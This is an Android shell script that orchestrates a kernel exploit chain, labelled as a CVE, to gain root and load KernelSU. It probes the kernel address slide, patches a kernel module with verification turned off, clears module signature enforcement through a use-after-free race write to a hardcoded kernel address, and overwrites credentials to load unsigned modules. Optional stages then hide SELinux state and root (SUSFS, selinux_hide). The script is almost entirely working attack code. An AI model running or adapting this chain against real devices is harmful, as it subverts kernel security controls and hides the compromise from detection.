#!/system/bin/sh
# CVE-2026-99490 route4 (credload) + ko-dynpatch dynamic LKM.
#   preflight -> slideprobe -> kopatch manager LKM -> clear sig_enforce (UAF) ->
#   credload (caps race -> 2 AVC nodes -> init_module main KO + ksuhook + ksud)
#   -> su check -> crown manager -> ksufeature (FinaSU) -> selinux_hide -> susfs
set -u
SELF_DIR=${0%/*}
. "${COMMON_SH:-$SELF_DIR/common.sh}"

EXP=${EXP:-$BIN/cve99490}
PROFILE=${PROFILE:-$BUNDLE/profiles/99490.profile}
KOPATCH=${KOPATCH:-$BIN/kopatch}
KO_IN=${KO_IN:-$MGR/manager.ko}
KSUD=${KSUD:-$MGR/ksud}
_SYMS_REL=${RELEASE:-$(meta_val RELEASE)}
SYMS=${SYMS:-$BUNDLE/syms/$_SYMS_REL.txt}
KO2=${KO2:-$BIN/ksuhook.ko}
KSUSELHIDE=${KSUSELHIDE:-$BIN/ksuselhide.ko}
KSUFEATURE=${KSUFEATURE:-$BIN/ksufeature.ko}
SUCALL=${SUCALL:-$BIN/sucall}
RELEASE=${RELEASE:-$(meta_val RELEASE)}
PKG=${PKG:-$(meta_val PKG)}
FLAVOR=${FLAVOR:-$(meta_val FLAVOR)}
CERT_SIZE=${CERT_SIZE:-$(meta_val CERT_SIZE)}
CERT_SHA256=${CERT_SHA256:-$(meta_val CERT_SHA256)}
MANAGER_AUTH=${MANAGER_AUTH:-$(meta_val MANAGER_AUTH)}
MANAGER_AUTH=${MANAGER_AUTH:-auto}
MODARGS=${MODARGS:-allow_shell=1}
MODARGS2=${MODARGS2:-}

RELEASE=${RELEASE:-6.1.157-android14-11-g84ffa64b710b}
UPTIME_MIN=${UPTIME_MIN:-120}
CREDLOAD_MAX_PATCH=${CREDLOAD_MAX_PATCH:-32}
CREDLOAD_MAX_PROBE=${CREDLOAD_MAX_PROBE:-2000}
DYN_LATE_LOAD=${DYN_LATE_LOAD:-0}
DYN_SU_CHECK=${DYN_SU_CHECK:-1}
DYN_CROWN_MANAGER=${DYN_CROWN_MANAGER:-1}
DYN_SELHIDE=${DYN_SELHIDE:-1}
DYN_KSUFEATURE=${DYN_KSUFEATURE:-1}
DYN_SUSFS=${DYN_SUSFS:-0}
MGR_PKG=${MGR_PKG:-$PKG}
SIG_ENFORCE_LINK=0xffffffc00a5a01a0

LMODE=${EXTRACTKIT_LOADER:-kopatch}
if [ "$LMODE" != "kopatch" ]; then
  fail lateload_unsupported "EK-99490 credload 内建 finit_module 装载主 KO，不能改为 ksud late-load；请选 kopatch" 2
fi

# ---- 0) preflight -----------------------------------------------------
step preflight "环境检查"
rel=$(uname -r)
[ "$rel" = "$RELEASE" ] || fail bad_kernel "got=$rel want=$RELEASE" 2
for f in "$EXP" "$PROFILE" "$KOPATCH" "$KO_IN" "$SYMS" "$KO2" "$KSUD" "$SUCALL"; do
  need_file "$f"
done
chmodx "$EXP" "$KOPATCH" "$KSUD" "$SUCALL"
check_modargs "$MODARGS" "$KO_IN"
up=$(uptime_s)
[ "$up" -ge "$UPTIME_MIN" ] || fail "uptime_${up}s" "need ${UPTIME_MIN}s" 2
check_armed
mod_live kernelsu && fail ksu_already_live "need a clean boot" 2
pw=$(cat /proc/sys/kernel/panic_on_warn 2>/dev/null)
if [ -n "${pw:-}" ] && [ "$pw" != "0" ]; then
  fail "panic_on_warn=$pw" "fake path has an intentional WARN; must be 0" 2
fi
mark_armed
export CVE99490_PROFILE="$PROFILE"
export WACOM_99490_RACE=1 WORKTOUCH_RACE=1
ok preflight "release=$rel uptime=${up}s pkg=$PKG"

# ---- 1) slide ----------------------------------------------------------
step slide "slideprobe"
"$EXP" slideprobe >"$WORK/slideprobe.txt" 2>&1
slide=$(grep -o 'slide=0x[0-9a-f]*' "$WORK/slideprobe.txt" | head -1 | cut -d= -f2)
[ -n "${slide:-}" ] || fail no_slide "$(tail -1 "$WORK/slideprobe.txt" 2>/dev/null)" 3
ok slide "$slide"

# ---- 2) kopatch --------------------------------------------------------
step kopatch "修补管理器 LKM"
KO_OUT="$WORK/ko.patched.ko"
rm -f "$KO_OUT"
"$KOPATCH" "$KO_IN" "$KO_OUT" "$SYMS" "$slide" "$RELEASE" \
  --no-verify --no-track --flavor "$FLAVOR" >"$WORK/kopatch.txt" 2>&1
kp=$?
log "kopatch_rc=$kp $(grep -E 'PATCHED=' "$WORK/kopatch.txt" | tail -1)"
grep -qE 'PATCHED=[0-9]+ MISSING=0' "$WORK/kopatch.txt" || {
  cat "$WORK/kopatch.txt" >>"$LOG" 2>/dev/null; fail ko_patch_miss "rc=$kp" 4; }
ok kopatch "$(grep -E 'PATCHED=' "$WORK/kopatch.txt" | tail -1)"

# ---- 3) clear sig_enforce ---------------------------------------------
step sigenf "清除 sig_enforce"
( P3_ABS_LINK="$SIG_ENFORCE_LINK" P3_WDATA=0000000000000000 P3_WCOUNT=2 P3_WSIZE=32 P3_WRSIZE=0 \
  P3_ABS_BURST=6 WACOM_99490_RACE=1 WORKTOUCH_RACE=1 \
  "$EXP" worktouch_race 1024 2>&1; echo "RC=$?" >"$WORK/sigenf.rc" ) | tee "$WORK/sigenf.txt"
log "sigenf_rc=$(sed 's/RC=//' "$WORK/sigenf.rc" 2>/dev/null)"
ok sigenf "rc=$(sed 's/RC=//' "$WORK/sigenf.rc" 2>/dev/null)"

# ---- 4) credload --------------------------------------------------------
step credload "credload + 加载主 KO"
( CREDLOAD_KO="$KO_OUT" CREDLOAD_MODARGS="$MODARGS" CREDLOAD_MAX_PATCH="$CREDLOAD_MAX_PATCH" \
  CREDLOAD_MAX_PROBE="$CREDLOAD_MAX_PROBE" \
  CREDLOAD_KO2="$KO2" CREDLOAD_MODARGS2="$MODARGS2" \
  CREDLOAD_KSUD="$KSUD" \
  P3_CREDLEAK=1 P3_WOFF=0x30 P3_WDATA=ffffffffffffffffffffffffffffffff \
  P3_WSIZE=32 P3_WRSIZE=0 \
  "$EXP" credload 2>&1; echo "RC=$?" >"$WORK/credload.rc" ) | tee "$WORK/credload.txt"
rc=$(sed 's/RC=//' "$WORK/credload.rc" 2>/dev/null); rc=${rc:-7}
log "credload_rc=$rc"
grep -E 'CREDLOAD|CREDPROBE|CREDLOAD2|PATCH|loaded|ko2_live' "$WORK/credload.txt" | tail -20 >>"$LOG" 2>/dev/null
# 成功只看 /proc/modules 模块在位；credload rc 非 0 只做诊断。
if ! mod_live kernelsu; then
  fail "credload_rc_$rc" "credload failed rc=$rc（rc=4=patch budget，需调大 CREDLOAD_MAX_PATCH/PROBE 并重启后再试）" 5
fi
log "ko2_live=$(mod_count ksuhook) kernelsu=$(mod_count kernelsu) enforce=$(getenforce 2>/dev/null)"
ok credload "kernelsu=$(mod_count kernelsu) ksuhook=$(mod_count ksuhook)"

# ---- 5) ksufeature (FinaSU: kernel_umount / su_compat handlers) --------
if [ "$DYN_KSUFEATURE" = 1 ] && [ -f "$KSUFEATURE" ]; then
  if "$SUCALL" "/data/adb/ksud feature check kernel_umount" 2>&1 | grep -q '^unsupported'; then
    step ksufeature "补注册 kernel_umount / su_compat"
    ( "$SUCALL" "insmod '$KSUFEATURE'" 2>&1; echo "RC=$?" >"$WORK/ksufeature.rc" ) | tee "$WORK/ksufeature.txt"
    log "ksufeature_rc=$(sed 's/RC=//' "$WORK/ksufeature.rc" 2>/dev/null) live=$(mod_count ksufeature)"
    "$SUCALL" "/data/adb/ksud feature check kernel_umount" 2>&1 | tee "$WORK/ksufeature_check.txt" || true
    log "kernel_umount=$(grep -Eo 'supported|unsupported' "$WORK/ksufeature_check.txt" | head -1)"
    if [ "$(mod_count ksufeature)" = 1 ] || grep -q '^supported' "$WORK/ksufeature_check.txt" 2>/dev/null; then ok ksufeature live; else warn ksufeature "not live"; fi
  fi
fi

# ---- 6) optional late-load ---------------------------------------------
if [ "$DYN_LATE_LOAD" = 1 ]; then
  step lateload "ksud late-load"
  ( "$SUCALL" "/data/adb/ksud late-load --allow-shell --package-name ${MGR_PKG:-$PKG}" 2>&1; \
    echo "RC=$?" >"$WORK/lateload.rc" ) | tee "$WORK/lateload.txt"
  log "lateload_rc=$(sed 's/RC=//' "$WORK/lateload.rc" 2>/dev/null)"
fi

# ---- 7) verify su ------------------------------------------------------
maybe_sucheck

# ---- 7b) hme_fix panic guard (Honor hyperhold) -------------------------
maybe_hme_fix

# ---- 8) crown manager --------------------------------------------------
maybe_crown

# ---- 9) optional selinux_hide -----------------------------------------
maybe_selhide

# ---- 9b) optional ksuhook probe_mode -----------------------------------
maybe_ksuhook_mode

# ---- 10) optional SUSFS ------------------------------------------------
maybe_susfs

final_report
